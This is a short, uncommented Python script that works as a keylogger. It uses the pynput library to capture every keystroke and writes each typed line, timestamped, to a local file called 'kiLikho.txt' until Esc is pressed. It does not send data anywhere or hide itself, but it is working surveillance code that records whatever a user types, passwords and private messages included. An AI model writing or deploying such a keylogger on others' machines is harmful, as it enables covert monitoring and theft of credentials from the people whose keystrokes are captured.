from pynput.keyboard import Key, Listener
import logging

logging.basicConfig(
    filename="kiLikho.txt",
    level=logging.DEBUG,
    format="%(asctime)s: %(message)s"
)

typedBuffer = []
def keyPressed(key):
    global typedBuffer
    try:
        typedBuffer.append(key.char)
    except AttributeError:
        if key == Key.space:
            typedBuffer.append(' ')
        elif key == Key.enter:
            text = ''.join(typedBuffer)
            if text:
                logging.info(text)
            typedBuffer = []
        elif key == Key.backspace:
            if typedBuffer:
                typedBuffer.pop()
        elif key == Key.esc:
            text = ''.join(typedBuffer)
            if text:
                logging.info(text)
            return False
    return True


if __name__ == "__main__":
    with Listener(on_press=keyPressed) as listener:
        listener.join()
